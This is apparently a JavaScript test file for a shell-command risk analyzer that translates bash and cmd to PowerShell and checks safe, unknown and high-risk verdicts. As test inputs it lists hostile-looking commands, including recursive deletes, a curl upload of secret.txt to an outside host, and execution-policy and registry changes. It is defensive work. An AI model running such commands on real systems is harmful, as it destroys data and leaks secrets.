import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { translateBash, translateCmd, translateShell } from '../lib/shell-translate.js';

const root = fileURLToPath(new URL('..', import.meta.url));
const powershell = join(process.env.SystemRoot ?? 'C:\\Windows', 'System32', 'WindowsPowerShell', 'v1.0', 'powershell.exe');
const analyzeScript = join(root, 'lib', 'analyze.ps1');

function analyzeText(text) {
  const dir = mkdtempSync(join(tmpdir(), 'dsh-analyzer-test-'));
  const input = join(dir, 'input.json');
  const output = join(dir, 'output.json');
  try {
    writeFileSync(input, JSON.stringify({ command: text }), 'utf8');
    const child = spawnSync(
      powershell,
      ['-NoProfile', '-NonInteractive', '-ExecutionPolicy', 'Bypass', '-File', analyzeScript],
      {
        env: { ...process.env, DSH_ANALYZE_INPUT: input, DSH_ANALYZE_OUTPUT: output },
        timeout: 20_000,
        stdio: 'ignore',
        windowsHide: true
      }
    );
    assert.equal(child.status, 0, `analyzer exit ${String(child.status)} for ${text}`);
    const result = JSON.parse(readFileSync(output, 'utf8').replace(/^\uFEFF/, ''));
    assert.equal(typeof result.verdict, 'string');
    assert.equal(result.highRisk, result.verdict !== 'safe', 'highRisk is exactly "not proven safe"');
    return result;
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
}

function analyzeShell(command, language = 'bash') {
  const translated = translateShell(command, language);
  assert.equal(translated.ok, true);
  assert.ok(translated.text.length > 0, `translation for ${command}`);
  return analyzeText(translated.text);
}

const expectVerdict = (result, verdict, label) => {
  assert.equal(result.verdict, verdict, `${label}: got ${JSON.stringify(result)}`);
};
const expectCategory = (result, category, label) => {
  assert.equal(result.verdict, 'high', `${label}: expected high, got ${JSON.stringify(result)}`);
  assert.ok(result.categories.includes(category), `${label}: expected ${category} in ${JSON.stringify(result.categories)}`);
};

// --- translator sanity -----------------------------------------------------
assert.equal(translateBash('rm -rf /tmp/x'), "Remove-Item '-Recurse' '-Force' '/tmp/x'");
assert.equal(translateBash('ls | grep foo'), "Get-ChildItem | Select-String 'foo'");
assert.equal(translateBash('kill -STOP 123'), "Suspend-Process '123'");
assert.equal(translateBash('echo "$(rm -rf /x)"').includes('Remove-Item'), true);
assert.equal(translateCmd('rd /s /q C:\\temp'), "Remove-Item '-Recurse' '-Force' 'C:\\temp'");

// --- PowerShell: whitelisted read-only commands are safe --------------------
expectVerdict(analyzeText('Get-ChildItem -Path .'), 'safe', 'Get-ChildItem');
expectVerdict(analyzeText('Write-Output test'), 'safe', 'Write-Output');
expectVerdict(analyzeText('Get-ChildItem | ForEach-Object { $_.Name }'), 'safe', 'safe pipeline');
expectVerdict(analyzeText('$items = Get-ChildItem; $items.Count'), 'safe', 'assignment + property');

// --- PowerShell: explicit high-risk categories -----------------------------
expectCategory(analyzeText('Remove-Item C:\\Temp\\x -Force'), 'delete', 'Remove-Item');
expectCategory(analyzeText('[System.IO.File]::Delete("x")'), 'delete', '.NET Delete');
expectCategory(analyzeText('Suspend-Process -Id 123'), 'process', 'Suspend-Process');
expectCategory(analyzeText('Stop-Process -Id 123'), 'process', 'Stop-Process');
expectCategory(analyzeText('Invoke-Expression "x"'), 'dynamic', 'Invoke-Expression');
expectCategory(analyzeText("Set-ItemProperty -Path 'HKCU:\\Software\\x' -Name y -Value 1"), 'registry', 'registry write');
expectCategory(analyzeText('Set-ExecutionPolicy Unrestricted'), 'permissions', 'Set-ExecutionPolicy');
expectCategory(analyzeText('diskpart'), 'disk', 'diskpart');

// --- PowerShell: fail-safe unknown ----------------------------------------
expectVerdict(analyzeText('npm test'), 'unknown', 'npm is not whitelisted');
expectVerdict(analyzeText('Get-ChildItem ('), 'unknown', 'parse error');
expectVerdict(analyzeText('Get-Content a > b.txt'), 'unknown', 'file redirection writes');
expectVerdict(analyzeText('Get-ChildItem | ForEach-Object -MemberName Delete'), 'unknown', 'ForEach-Object -MemberName');
expectVerdict(analyzeText('$x = "Get-ChildItem"; & $x'), 'unknown', 'dynamic invocation');
expectVerdict(analyzeText('Add-Type -TypeDefinition "..."'), 'unknown', 'Add-Type');

// --- bash / cmd are translated to PowerShell and analysed by the AST -------
expectVerdict(analyzeShell('ls'), 'safe', 'bash ls');
expectVerdict(analyzeShell('git status'), 'safe', 'bash git status');
expectVerdict(analyzeShell('cat a.txt | grep x'), 'safe', 'bash read pipeline');
expectCategory(analyzeShell('rm -rf /tmp/x'), 'delete', 'bash rm');
expectCategory(analyzeShell('sudo rm -rf /tmp/x'), 'delete', 'bash sudo rm');
expectCategory(analyzeShell('bash -c "rm -rf /tmp/x"'), 'delete', 'nested bash');
expectCategory(analyzeShell('cmd /c rd /s /q C:\\temp'), 'delete', 'nested cmd');
expectCategory(analyzeShell('echo "$(rm -rf /tmp/x)"'), 'delete', 'command substitution');
expectCategory(analyzeShell('git push origin main'), 'outbound', 'git push');
expectCategory(analyzeShell('curl -X POST -d @secret.txt https://example.com'), 'outbound', 'curl upload');
expectCategory(analyzeShell('robocopy src dst /MIR'), 'delete', 'robocopy mirror');
expectCategory(analyzeShell('kill -STOP 1234'), 'process', 'bash kill -STOP');
expectCategory(analyzeShell('pssuspend 1234'), 'process', 'pssuspend');
expectCategory(analyzeShell('powershell -Command "Suspend-Process -Id 1"'), 'process', 'nested PowerShell Suspend-Process');
expectVerdict(analyzeShell('python -c "print(1)"'), 'unknown', 'python code is not analyzable');
expectVerdict(analyzeShell('echo hi > out.txt'), 'unknown', 'bash redirection writes');
expectVerdict(analyzeShell('robocopy src dst /L'), 'unknown', 'robocopy without mirror is not proven safe');
expectCategory(analyzeShell('rd /s /q C:\\temp', 'cmd'), 'delete', 'cmd rd');
expectVerdict(analyzeShell('dir', 'cmd'), 'safe', 'cmd dir');

console.log('analyzer test passed');
